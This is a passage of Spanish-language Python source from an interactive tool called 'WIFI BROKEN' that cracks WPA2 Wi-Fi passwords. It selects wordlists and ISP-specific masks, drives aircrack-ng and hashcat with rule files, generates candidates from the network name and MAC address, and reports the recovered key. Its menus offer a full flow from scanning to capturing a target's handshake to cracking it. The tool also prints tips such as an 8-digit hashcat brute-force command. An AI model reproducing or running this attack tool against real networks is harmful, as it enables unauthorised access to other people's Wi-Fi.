    scored = sorted([(score_wl(w,profile), w) for w in wls],
                    key=lambda x: -x[0][0])
    scored = [(sc,rs,w) for (sc,rs),w in scored if sc >= -5]

    if scored:
        print(f"  {DGR}{'#':>3}  {'Pts':>5}  {'Nombre':<32} {'Tamaño':>9}  Relevancia{RS}")
        thin(72)
        for i,(sc,rs,w) in enumerate(scored[:18]):
            try:
                mb = os.path.getsize(w)/(1024*1024)
                sz = f"{mb:.1f}MB" if mb>=1 else f"{os.path.getsize(w)//1024}KB"
            except: sz="?"
            sc_c  = DR if sc>=70 else DY if sc>=30 else DC
            rec   = f"  {DR}← TOP{RS}" if sc>=70 else ""
            print(f"  {DGR}[{DR}{i+1:>2}{DGR}]{RS}  "
                  f"{sc_c}{sc:>4}p{RS}  "
                  f"{W if sc>=50 else DGR}{os.path.basename(w)[:31]:<32}{RS} "
                  f"{DY}{sz:>9}{RS}  "
                  f"{DGR}{rs[:30]}{RS}{rec}")
        thin(72)
    else:
        warn("Sin diccionarios locales.")
        print(f"""
  {LG}Descarga los más efectivos para WPA2:{RS}
  {DC}wget https://weakpass.com/wordlist/1 -O {SCRIPT_DIR}/weakpass_latin.txt{RS}
  {DC}cp /usr/share/wordlists/rockyou.txt {SCRIPT_DIR}/{RS}
""")

    # Opción máscara ISP
    strat = profile.get("strategy")
    if strat and strat.get("masks"):
        nl()
        print(f"  {DR}[RECOMENDADO]{RS} {W}Ataque por máscara para {profile['isp'].upper()}{RS}")
        print(f"  {DGR}Genera contraseñas con el patrón exacto del router{RS}")
        print(f"  {DGR}Máscaras: {', '.join(strat['masks'])}{RS}")
        if ask("¿Usar máscara como primera opción? [S/n]").lower() != "n":
            return {"mode":"mask","masks":strat["masks"],
                    "wordlists":[],"profile":profile}

    if not scored:
        p = ask("Ruta del diccionario:")
        return {"mode":"wordlist","wordlists":[p] if os.path.exists(p) else [],"profile":profile}

    nl()
    print(f"  {DGR}Elige número(s) separados por coma — Enter=top 1 — 'all'=todos{RS}\n")
    sel = ask("Diccionarios:").strip()

    if not sel:
        selected = [scored[0][2]]
    elif sel.lower() == "all":
        selected = [w for _,_,w in scored]
    else:
        try:
            idxs = [int(x.strip())-1 for x in sel.split(",")]
            selected = [scored[i][2] for i in idxs if 0<=i<len(scored)]
        except:
            selected = [scored[0][2]]

    nl()
    for w in selected: info(f"→ {os.path.basename(w)}")
    return {"mode":"wordlist","wordlists":selected,"profile":profile}

# ── CRACKEO ───────────────────────────────────────────────────────────────────

def progress_aircrack(cap_file, wl_path):
    """aircrack con barra de progreso en tiempo real"""
    result = None
    total  = 0
    tested = 0

    try:
        total_r = run(["wc","-l",wl_path], timeout=15)
        if total_r:
            m = re.match(r"\s*(\d+)", total_r.stdout)
            if m: total = int(m.group(1))
    except: pass

    proc = subprocess.Popen(
        ["aircrack-ng","-w",wl_path,cap_file],
        stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True
    )

    last_pct = -1
    try:
        for line in proc.stdout:
            line = line.strip()
            if not line: continue

            # Capturar contraseña
            if "KEY FOUND" in line:
                m = re.search(r"\[\s*(.+?)\s*\]", line)
                if m: result = m.group(1)
                print(f"\r{' '*80}\r  {G}{line}{RS}")
                continue

            # Parsear progreso de aircrack
            m_keys = re.search(r"(\d[\d,]*)\s+keys tested", line)
            m_pct  = re.search(r"(\d+\.\d+)%", line)
            m_speed= re.search(r"(\d+[\d.]*)\s+k?/s", line, re.I)

            if m_keys:
                tested = int(m_keys.group(1).replace(",",""))

            pct  = float(m_pct.group(1)) if m_pct else (tested/total*100 if total>0 else 0)
            spd  = m_speed.group(1) if m_speed else "?"

            if pct != last_pct:
                last_pct = pct
                filled = int(pct * 25 // 100)
                bar    = f"{DR}{'█'*filled}{DGR}{'░'*(25-filled)}{RS}"
                print(f"\r  {DGR}[{bar}{DGR}]{RS} "
                      f"{DR}{pct:6.2f}%{RS}  "
                      f"{DGR}{tested:>10,} keys{RS}  "
                      f"{DC}{spd} k/s{RS}   ",
                      end="", flush=True)

            # Mostrar líneas informativas no de progreso
            if any(k in line for k in ["BSSID","Network","Passphrase","Master","Transcient"]):
                print(f"\r{' '*80}\r  {DGR}{line}{RS}")

    except KeyboardInterrupt:
        proc.terminate()
        print(f"\r{' '*80}\r  {DY}Interrumpido.{RS}")

    proc.wait()
    print()
    return result

def progress_hashcat(hc_file, cmd_extra=None):
    """hashcat con barra de progreso parseando su output"""
    result  = None
    cmd     = ["hashcat","-m","22000",hc_file,
               "--status","--status-timer=3","--potfile-disable"] + (cmd_extra or [])
    proc    = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)

    speed   = "?"
    eta     = "?"
    prog    = 0.0
    cands   = 0
    last_pct= -1.0

    try:
        for line in proc.stdout:
            line = line.strip()
            if not line: continue

            # Parsear líneas de estado de hashcat
            m_prog  = re.search(r"Progress\.*:\s+(\d+)/(\d+)", line)
            m_speed = re.search(r"Speed\.*#\*+\.*:\s+([\d.]+ \S+/s)", line)
            m_eta   = re.search(r"Time\.Estimated\.*:\s+(.+)", line)
            m_cands = re.search(r"Candidates\.*#\S+\.*:\s+(.+)", line)

            if m_prog:
                done  = int(m_prog.group(1))
                total = int(m_prog.group(2))
                prog  = done/total*100 if total>0 else 0
                cands = done

            if m_speed: speed = m_speed.group(1)
            if m_eta:   eta   = m_eta.group(1).strip()

            if abs(prog - last_pct) >= 0.05 or m_prog:
                last_pct = prog
                filled   = int(prog*25//100)
                bar      = f"{DR}{'█'*filled}{DGR}{'░'*(25-filled)}{RS}"
                print(f"\r  {DGR}[{bar}{DGR}]{RS} "
                      f"{DR}{prog:6.2f}%{RS}  "
                      f"{DGR}{cands:>12,} keys{RS}  "
                      f"{DC}{speed:<14}{RS}  "
                      f"{DGR}ETA {eta[:16]}{RS}   ",
                      end="", flush=True)

            # Líneas informativas
            if any(k in line for k in ["Session","Hash.Mode","Input.Base","Recovered"]):
                if "Recovered" not in line or "0/" not in line:
                    print(f"\r{' '*90}\r  {DGR}{line}{RS}")

    except KeyboardInterrupt:
        proc.terminate()
        print(f"\r{' '*90}\r  {DY}Interrumpido — verificando resultado...{RS}")

    proc.wait()
    print()

    # Ver si encontró algo
    r = run(["hashcat","-m","22000",hc_file,"--show","--potfile-disable"])
    if r and r.stdout.strip():
        result = r.stdout.strip().split(":")[-1]
    return result

def crack_with_aircrack(cap_file, wl_config):
    wls     = wl_config.get("wordlists",[])
    profile = wl_config.get("profile",{})

    if not wls:
        err("Sin diccionarios para aircrack."); return None

    # Combinar diccionarios
    if len(wls) > 1:
        combined = f"/tmp/wb_ac_{int(time.time())}.txt"
        info(f"Combinando {len(wls)} diccionarios...")
        with open(combined,"wb") as out:
            for wl in wls:
                with open(wl,"rb") as f: out.write(f.read())
        wl_use = combined
    else:
        wl_use = wls[0]
        combined = None

    nl()
    info(f"aircrack-ng  ←  {os.path.basename(wl_use)}")
    try:
        sz = os.path.getsize(wl_use)/(1024*1024)
        info(f"Tamaño: {sz:.1f} MB")
    except: pass
    thin(70)
    print(f"  {DGR}Ctrl+C para interrumpir y pasar al siguiente método{RS}")
    thin(70); nl()

    result = progress_aircrack(cap_file, wl_use)
    if combined and os.path.exists(combined): os.remove(combined)
    return result

def crack_with_hashcat(cap_file, wl_config):
    if not shutil.which("hashcat") or not shutil.which("hcxpcapngtool"):
        err("Instala hashcat + hcxtools: sudo apt install hashcat hcxtools -y")
        return None

    profile = wl_config.get("profile",{})
    strat   = profile.get("strategy")

    # Convertir .cap → .hc22000
    hc = cap_file.replace("-01.cap",".hc22000").replace(".cap",".hc22000")
    if not hc.endswith(".hc22000"): hc = cap_file + ".hc22000"

    if not os.path.exists(hc):
        info("Convirtiendo .cap → .hc22000...")
        r = run(["hcxpcapngtool",cap_file,"-o",hc],timeout=30)
        if not r or not os.path.exists(hc) or os.path.getsize(hc) == 0:
            dead("Conversión fallida.")
            tip("Verifica que el .cap contiene paquetes EAPOL/handshake")
            return None
        ok(f"Convertido: {os.path.basename(hc)}")

    result = None
    rdir   = "/usr/share/hashcat/rules"

    # ── FASE 1: Máscara ISP ──────────────────────────────────
    if wl_config.get("mode") == "mask" or (strat and strat.get("masks")):
        masks = wl_config.get("masks") or (strat or {}).get("masks",[])
        for mask in masks:
            if result: break
            nl()
            print(f"  {DR}[FASE 1 — MÁSCARA]{RS} {W}{mask}{RS}")
            if strat: info(strat["desc"])
            thin(70)
            result = progress_hashcat(hc, ["-a","3",mask,"-w","3"])
            if result: break

    if result: return result

    # ── FASE 2: Diccionario + reglas ────────────────────────
    wls = wl_config.get("wordlists",[])
    if wls:
        if len(wls) > 1:
            combined = f"/tmp/wb_hc_{int(time.time())}.txt"
            with open(combined,"wb") as out:
                for wl in wls:
                    with open(wl,"rb") as f: out.write(f.read())
            wl_use = combined
        else:
            wl_use = wls[0]
            combined = None

        nl()
        print(f"  {DR}[FASE 2 — DICCIONARIO]{RS}")
        print(f"\n  {DGR}Modo de ataque:{RS}")
        print(f"  {DGR}[1]{RS} Solo diccionario         {DGR}rápido{RS}")
        print(f"  {DGR}[2]{RS} + best64 rules           {DGR}variantes comunes (recomendado){RS}")
        print(f"  {DGR}[3]{RS} + d3ad0ne rules          {DGR}cobertura extendida{RS}")
        print(f"  {DGR}[4]{RS} + OneRule / rockyou30k   {DGR}máxima cobertura, lento{RS}")
        print(f"  {DGR}[5]{RS} Todas las reglas en sec  {DGR}exhaustivo{RS}\n")
        modo = ask("Modo [1-5] (Enter=2):").strip() or "2"

        rule_combos = {
            "1": [],
            "2": [f"{rdir}/best64.rule"] if os.path.exists(f"{rdir}/best64.rule") else [],
            "3": [f"{rdir}/d3ad0ne.rule"] if os.path.exists(f"{rdir}/d3ad0ne.rule") else [],
            "4": next(([f"{rdir}/{rf}"] for rf in
                       ["OneRuleToRuleThemAll.rule","rockyou-30000.rule","best64.rule"]
                       if os.path.exists(f"{rdir}/{rf}")), []),
            "5": [f"{rdir}/{rf}" for rf in
                  ["best64.rule","d3ad0ne.rule","rockyou-30000.rule"]
                  if os.path.exists(f"{rdir}/{rf}")],
        }
        rules = rule_combos.get(modo, [])

        if rules:
            for rule in rules:
                if result: break
                info(f"Reglas: {os.path.basename(rule)}")
                thin(70)
                result = progress_hashcat(hc, [wl_use,"-r",rule,"-w","2"])
        else:
            thin(70)
            result = progress_hashcat(hc, [wl_use,"-w","2"])

        if combined and os.path.exists(combined): os.remove(combined)

    if result: return result

    # ── FASE 3: Variantes del ESSID/BSSID ────────────────────
    nl()
    print(f"  {DR}[FASE 3 — VARIANTES ESSID/BSSID]{RS}")
    info("Genera contraseñas derivadas del nombre de la red...")
    essid   = profile.get("essid","")
    bssid   = profile.get("bssid","")
    custom  = f"/tmp/wb_custom_{int(time.time())}.txt"
    with open(custom,"w") as f:
        bases = [essid, essid.replace(" ",""), essid.replace(" ","_"),
                 bssid.replace(":",""), bssid[-8:].replace(":",""),
                 bssid[-11:].replace(":","")]
        for base in filter(None, bases):
            for sfx in ["","1","12","123","1234","12345","123456",
                        "!","@","#","2024","2025","2026","wifi","Wifi"]:
                f.write(f"{base}{sfx}\n")
            for pfx in ["wifi","WiFi","clave","Clave","pass","Pass","key","Key"]:
                f.write(f"{pfx}{base}\n")
    thin(70)
    result = progress_hashcat(hc, [custom,"-w","2"])
    if os.path.exists(custom): os.remove(custom)

    return result

def do_crack(cap_file, wl_config, method):
    box("CRACKING", f"método: {method}", DR)
    result = None
    if method == "aircrack":
        result = crack_with_aircrack(cap_file, wl_config)
    elif method == "hashcat":
        result = crack_with_hashcat(cap_file, wl_config)
    elif method == "ambos":
        if wl_config.get("wordlists"):
            info("Iniciando con aircrack-ng...")
            result = crack_with_aircrack(cap_file, wl_config)
        if not result:
            nl(); warn("Sin resultado. Continuando con hashcat...")
            result = crack_with_hashcat(cap_file, wl_config)
    return result

def select_method(wl_config):
    has_hc = bool(shutil.which("hashcat"))
    has_hx = bool(shutil.which("hcxpcapngtool"))

    nl(); thin()
    print(f"  {DGR}MÉTODO          MOTOR  VELOCIDAD      NOTAS{RS}")
    thin()
    opts = []
    opts.append("aircrack")
    print(f"  {DGR}[{DR}1{DGR}]{RS} aircrack-ng   {DGR}CPU{RS}    {DGR}lento{RS}          {DIM}directo con .cap{RS}")
    if has_hc and has_hx:
        opts.append("hashcat")
        print(f"  {DGR}[{DR}2{DGR}]{RS} hashcat       {DR}GPU{RS}    {G}muy rápido{RS}     {DIM}requiere .hc22000, 3 fases{RS}")
        opts.append("ambos")
        print(f"  {DGR}[{DR}3{DGR}]{RS} aircrack+hc   {DR}CPU+GPU{RS} {DY}completo{RS}       {DIM}aircrack primero, hc después{RS}")
    else:
        print(f"  {DGR}[ ]{RS} hashcat       {DGR}---{RS}    {DGR}no disponible{RS}  {DIM}apt install hashcat hcxtools{RS}")
    thin()
    nl()
    tip(f"Recomendado: {'hashcat (GPU mucho más rápido)' if has_hc and has_hx else 'aircrack-ng'}")
    nl()
    while True:
        s = ask(f"Método [1-{len(opts)}]:")
        try:
            i = int(s)-1
            if 0 <= i < len(opts): return opts[i]
        except: pass
        warn("Inválido.")

def show_result(result, target, cap_file):
    banner()
    if result:
        found_box(result)
        print(f"  {DGR}ESSID    {RS}{W}{target.get('essid','?')}{RS}")
        print(f"  {DGR}BSSID    {RS}{DC}{target.get('bssid','?')}{RS}")
        print(f"  {DGR}CANAL    {RS}{DC}{target.get('channel','?')}{RS}")
        print(f"  {DGR}CIFRADO  {RS}{DC}{target.get('enc','?')} {target.get('cipher','')}{RS}")
        print(f"  {DGR}PASSWORD {RS}{DR}{BLD}{result}{RS}")
        nl(); thin()
        save_result(result, target, cap_file)
        nl()
    else:
        nl()
        dead("Contraseña no encontrada en los recursos usados.")
        nl()
        print(f"  {DGR}¿Qué hacer ahora?{RS}")
        tip(f"Descarga weakpass: wget https://weakpass.com/wordlist/1 -O {SCRIPT_DIR}/weakpass.txt")
        tip("Genera diccionario numérico: crunch 8 8 0123456789 -o numeros8.txt")
        tip(f"Ataque fuerza bruta 8 dígitos:")
        print(f"  {DC}  hashcat -m 22000 {cap_file.replace('-01.cap','.hc22000')} -a 3 ?d?d?d?d?d?d?d?d{RS}")
        tip(f"El .cap sigue guardado: {DGR}{cap_file}{RS}")
        nl()
    pause()

# ── CAPTURAS GUARDADAS ────────────────────────────────────────────────────────

def menu_saved():
    box("CAPTURAS GUARDADAS", f"→ {CAPS_DIR}")
    caps = list_saved_caps()

    if not caps:
        warn("Sin capturas guardadas.")
        tip(f"Se guardarán en: {CAPS_DIR}")
        pause(); return

    print(f"  {DGR}{'#':>3}  {'Red':<35} {'KB':>6}  {'Fecha':<14}  Estado{RS}")
    thin(72)
    for i,c in enumerate(caps):
        meta   = c.get("meta",{})
        essid  = meta.get("essid", c["net"])[:33]
        bssid  = meta.get("bssid","?")[-8:]
        label  = f"{essid} [{bssid}]"

        # Verificar si ya fue crackeado
        res_pattern = os.path.join(RESULTS_DIR,
            f"{re.sub(r'[^a-zA-Z0-9]','_',meta.get('essid',''))[:20]}*")
        cracked = bool(glob.glob(res_pattern))
        status  = f"{DG}[CRACKEADO]{RS}" if cracked else f"{DGR}pendiente{RS}"

        print(f"  {DGR}[{DR}{i+1:>2}{DGR}]{RS}  {W}{label:<35}{RS} "
              f"{DY}{c['size']:>5}KB{RS}  {DGR}{c['date']:<14}{RS}  {status}")

    thin(72); nl()
    sel = ask(f"Selecciona [1-{len(caps)}] o Enter para volver:")
    if not sel: return
    try:
        idx = int(sel)-1
        if 0 <= idx < len(caps):
            cap  = caps[idx]
            meta = cap.get("meta",{})
            target = {
                "essid":   meta.get("essid",  cap["net"]),
                "bssid":   meta.get("bssid",  "?"),
                "channel": meta.get("channel","?"),
                "enc":     meta.get("enc",    "WPA2"),
                "cipher":  meta.get("cipher", "CCMP"),
                "clients": meta.get("clients",[]),
            }
            ok(f"Cargado: {cap['path']}")
            wl_cfg = select_wordlists(target)
            if not wl_cfg.get("wordlists") and wl_cfg.get("mode") != "mask":
                err("Sin diccionarios."); return
            method = select_method(wl_cfg)
            result = do_crack(cap["path"], wl_cfg, method)
            show_result(result, target, cap["path"])
    except Exception as e:
        err(str(e))

# ── FLUJOS ────────────────────────────────────────────────────────────────────

def flujo_completo(iface):
    nets, clients = scan_networks(iface)
    if not nets: return

    target = select_target(nets, clients)
    if target == "RESCAN": return flujo_completo(iface)
    if not target: return

    cap_file = capture_handshake(iface, target)
    if not cap_file: return

    wl_cfg = select_wordlists(target)
    if not wl_cfg.get("wordlists") and wl_cfg.get("mode") != "mask":
        err("Sin diccionarios."); return

    method = select_method(wl_cfg)
    result = do_crack(cap_file, wl_cfg, method)
    show_result(result, target, cap_file)

def flujo_capture_only(iface):
    nl()
    print(f"  {DGR}[1]{RS} Escanear redes")
    print(f"  {DGR}[2]{RS} Ingresar datos manualmente\n")
    if ask("Opción [1/2]:") == "2":
        bssid   = ask("BSSID (AA:BB:CC:DD:EE:FF):").upper().strip()
        channel = ask("Canal:").strip()
        essid   = ask("ESSID:").strip() or "target"
        cli_raw = ask("MAC cliente (Enter=broadcast):").upper().strip()
        clis    = [cli_raw] if re.match(r"([0-9A-F]{2}:){5}[0-9A-F]{2}",cli_raw) else []
        target  = {"bssid":bssid,"channel":channel,"essid":essid,
                   "enc":"WPA2","cipher":"CCMP","clients":clis}
    else:
        nets, clients = scan_networks(iface)
        if not nets: return
        target = select_target(nets, clients)
        if target == "RESCAN": return flujo_capture_only(iface)
        if not target: return

    cap_file = capture_handshake(iface, target)
    if cap_file:
        nl()
        if ask("¿Crackear ahora? [S/n]").lower() != "n":
            wl_cfg = select_wordlists(target)
            if wl_cfg.get("wordlists") or wl_cfg.get("mode") == "mask":
                method = select_method(wl_cfg)
                result = do_crack(cap_file, wl_cfg, method)
                show_result(result, target, cap_file)

# ── MENÚ PRINCIPAL ────────────────────────────────────────────────────────────

def main_menu(iface):
    banner()
    caps_n = len(list_saved_caps())
    nl()
    print(f"  {DGR}Interfaz  {RS}{DR}{iface}{RS}    "
          f"{DGR}Capturas guardadas  {RS}{DR}{caps_n}{RS}    "
          f"{DGR}Capturas/{RS}{DIM}{CAPS_DIR}{RS}")
    nl(); sep()
    nl()
    print(f"  {DGR}[{DR}1{DGR}]{RS}  {W}Flujo completo{RS}            {DGR}escanear → capturar → crackear{RS}")
    print(f"  {DGR}[{DR}2{DGR}]{RS}  {W}Solo capturar{RS}             {DGR}tengo la red, quiero el handshake{RS}")
    print(f"  {DGR}[{DR}3{DGR}]{RS}  {W}Crackear captura guardada{RS}  {DGR}elegir .cap de sesiones anteriores{RS}")
    print(f"  {DGR}[{DR}4{DGR}]{RS}  {W}Cambiar interfaz{RS}")
    print(f"  {DGR}[{DR}0{DGR}]{RS}  {DR}Salir{RS}")
    nl(); sep(); nl()
    return ask("Opción:")

def main():
    check_root()
    check_deps()
    ensure_dirs()

    banner()
    nl()
    check_optional()
    iface = select_iface()

    while True:
        opt = main_menu(iface)
        if   opt == "1": flujo_completo(iface)
        elif opt == "2": flujo_capture_only(iface)
        elif opt == "3": menu_saved()
        elif opt == "4": iface = select_iface()
        elif opt == "0":
            info("Restaurando NetworkManager...")
            run(["service","NetworkManager","restart"])
            banner()
            nl()
            print(f"  {DR}WIFI BROKEN{RS}  {DGR}by {DR}@oxckap{RS}")
            nl()
            sys.exit(0)

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n\n  {DY}Interrumpido.{RS}")
        run(["service","NetworkManager","restart"])
        sys.exit(0)